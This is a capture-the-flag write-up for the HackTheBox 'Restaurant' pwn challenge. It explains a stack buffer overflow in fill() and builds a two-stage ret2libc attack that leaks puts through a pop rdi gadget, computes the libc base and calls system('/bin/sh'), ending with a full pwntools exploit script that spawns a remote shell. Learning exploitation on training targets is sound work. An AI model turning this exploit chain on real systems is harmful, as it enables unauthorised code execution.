---
title: Restaurant
description: Restaurant
date: '2026-12-03'
tags:
  - pwn
  - challenge
  - hackthebox
  - binary exploitation
  - ret2libc
published: true
slug: restaurant
category: Binary Exploitation / pwn
platform: HackTheBox
difficulty: Easy
---
# Restaurant - ret2libc Writeup

Before we start, here are the challenge files and the exploit script download.

[restaurant](/downloads/writeups/restaurant/restaurant)

[libc.so.6](/downloads/writeups/restaurant/libc-so.6)

Exploit script: 

[remote.py](/downloads/writeups/restaurant/remote.py)

---

## Checking the binary security

Let's start by checking the security of the binary:

![Screenshot From 2026-12-03 14-58-12](/images/writeups/restaurant/screenshot-from-2026-12-03-14-58-12.png)

The stack is Not executable, which means if we find a buffer overflow, we can't inject shellcode into the stack.

there isnt a stack canary and there isnt a PIE which will make everything easier for us.

---

## Reading the code

lets disassemble the code and understand it:

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  const char *v3; // rdx
  const char *v4; // rdx
  __int64 v5; // rdi
  __int64 v6; // rsi
  int v8; // [rsp+Ch] [rbp-4h] BYREF

  setup();
  color(byte_401250, "cyan", "bold");
  color("\nWhat would you like?", "green", v3);
  printf("\n1. Fill my dish.\n2. Drink something\n> ");
  __isoc99_scanf(&unk_401226, &v8);
  if ( v8 == 1 )
  {
    fill();
  }
  else
  {
    if ( v8 != 2 )
    {
      color("\nInvalid option! Exiting..\n", "red", "bold");
      exit(261);
    }
    drink(v5, v6, v4);
  }
  return 0;
}
```

scanf isnt vulnerable here because the format string uses %d, which only reads an integer. scanf goes by the format specifier, not the variable type, so we cant overflow it.

lets move on:

```c
if ( v8 == 1 )
  {
    fill();
  }
  else
  {
    if ( v8 != 2 )
    {
      color("\nInvalid option! Exiting..\n", "red", "bold");
      exit(261);
    }
    drink(v5, v6, v4);
  }
```

lets simplify this code:

```
IF option equals 1:
  fill()
ELSE IF option equals 2
  drink(v5,v6,v4) # we will move to this later
ELSE
  PRINT \nInvalid option! Exiting..\n in red color and bold
END IF
```

---

## Exploring fill() and drink()

lets go explore what fill() and drink is

```c
int __fastcall drink(__int64 a1, __int64 a2, const char *a3)
{
  const char *v3; // rax
  int v5; // [rsp+Ch] [rbp-4h] BYREF

  v5 = 0;
  color("\nWhat beverage would you like?", "green", a3);
  printf(a1Water2);
  __isoc99_scanf(&unk_401226, &v5);
  if ( v5 == 1 || v5 == 2 )
    v3 = "\nEnjoy your drink!";
  else
    v3 = "\nInvalid option";
  return puts(v3);
}
```

this is the drink function
this function asks for an integer input and then depending on that input, if its either 1 or a 2 it says enjoy your drink, if its anything else it says invalid option.

no vulnerability here.

moving on to fill()

```c
int fill()
{
  _QWORD buf[4]; // [rsp+0h] [rbp-20h] BYREF

  memset(buf, 0, sizeof(buf));
  color("\nYou can add these ingredients to your dish:", "green", "bold");
  puts(a1);
  color("You can also order something else.\n> ", "green", "bold");
  read(0, buf, 0x400u);
  return printf("\nEnjoy your %s", (const char *)buf);
}
```

_QWORD represents an 8-byte integer in IDA Pro decompilation
buf[4] allocates an array of 4 _QWORD elements (4 × 8 bytes = 32 bytes).
so our buffer's size is 32 bytes.

we can see that the program takes input at `read(0, buf, 0x400u);`
0x400u means 1024 in decimal

so we are allowed to write 1024 into a 32 byte buffer. stack buffer overflow confirmed.

---

## Finding the offset

lets go do it to get the offset using cyclic:

![Screenshot From 2026-12-03 15-13-26](/images/writeups/restaurant/screenshot-from-2026-12-03-15-13-26.png)

![Screenshot From 2026-12-03 15-13-50](/images/writeups/restaurant/screenshot-from-2026-12-03-15-13-50.png)

lets get the overwritten address of ret which is:

```
0x6161616c6161616b
```

![Screenshot From 2026-12-03 15-14-21](/images/writeups/restaurant/screenshot-from-2026-12-03-15-14-21.png)

offset is 40

---

## Planning the attack

now let's think of our approach, there is no win function, we cant execute shellcode, so lets try ret2libc

we have the libc library, and we have pop rdi gadgets in the assembly, classic ret2libc.

ret2libc we are going to use a poprdi ; ret gadget to pop puts@got (the address of puts's GOT entry) into rdi, then call puts@plt so it prints the value stored at that GOT entry, which is the real libc address of puts. then we can return to main to continue phase 2 and for the program to keep going and not crash.

so what we are trying to do is basically:

```
puts(puts@got)
```

lets find our rop gadget first, which is pop rdi ; ret

![Screenshot From 2026-12-03 15-18-14](/images/writeups/restaurant/screenshot-from-2026-12-03-15-18-14.png)

---

## Stage 1: leaking puts

our initial payload will be

```python
offset = 40
poprdi = 0x00000000004010a3
payload1 = b"A"*40 + p64(poprdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.sym["main"])
```

we need to send this after the second string : "> "

first one we will send it a 1 to get to the next menu:

```python
 p.recvuntil(b"> ")
 p.sendline(b"1")

 p.recvuntil(b"> ")
 p.sendline(payload1)
```

now we need to read the printed address using pwntools
this step took too much debugging and finding out exactly what to take into the variable.

but the code was:

```python
p.recvuntil(b"Enjoy your ")
p.recvuntil(b"A"*offset + p64(poprdi)[:3])

leak = p.recvn(6)
leaked_puts = u64(leak.ljust(8, b"\x00"))

log.info(f"Leaked puts: {hex(leaked_puts)}")
```

so now that we have the address of puts, we can get the offset of it from libc symbols:

```python
putsOffset = libc.sym["puts"]
```

now lets find libc's address

to find it out, the address of puts itself is greater than the address of libc in offset amount.

so we can substract them both to find libc's address

```python
libc.address = leaked_puts - putsOffset
```

---

## Stage 2: getting a shell

we have the address of libc, which means that we have the address of system and binsh, we can also use that same pop rdi ; ret gadget to pop binsh into rdi so that system can use it as an arguement in the function.

but we need to align the stack with one ret gadget, simple:

running `ROPgadget --binary ./restaurant | grep 'ret'`
gave us:

![Screenshot From 2026-12-03 15-27-10](/images/writeups/restaurant/screenshot-from-2026-12-03-15-27-10.png)

we can see it "ret"

```
0x000000000040063e
```

lets use that in stage 2 payload:

```python
system = libc.sym["system"]
bin_sh = next(libc.search(b"/bin/sh\x00"))

payload2 = b"A"*40 + p64(0x000000000040063e) + p64(poprdi) + p64(bin_sh) + p64(system)

# we can try to put ret before in multiple places till it works.

# now we send the 2nd payload:

p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(payload2)

p.interactive()
```

---

## Full exploit script

now we have a full exploit script:

```python
from pwn import *

context.binary = elf = ELF("./restaurant")
libc = ELF("./libc.so.6")

HOST = "CONNECTION IP"
PORT = CONNECTION PORT

p = remote(HOST, PORT)

offset = 40
poprdi = 0x00000000004010a3

payload = b"A"*offset + p64(poprdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.sym["main"])

p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(payload)

p.recvuntil(b"Enjoy your ")
p.recvuntil(b"A"*offset + p64(poprdi)[:3])

leak = p.recvn(6)
leaked_puts = u64(leak.ljust(8, b"\x00"))

log.info(f"Raw leak: {leak.hex()}")
log.info(f"Leaked puts@GLIBC: {hex(leaked_puts)}")

libc.address = leaked_puts - libc.sym["puts"]

system = libc.sym["system"]
bin_sh = next(libc.search(b"/bin/sh\x00"))

log.info(f"Libc base: {hex(libc.address)}")
log.info(f"system: {hex(system)}")
log.info(f"/bin/sh: {hex(bin_sh)}")

payload2 = b"A"*offset + p64(0x000000000040063e) + p64(poprdi) + p64(bin_sh) + p64(system)

p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(payload2)

p.interactive()
```

and then we can get a shell.

![Screenshot From 2026-12-03 17-14-51](/images/writeups/restaurant/screenshot-from-2026-12-03-17-14-51.png)
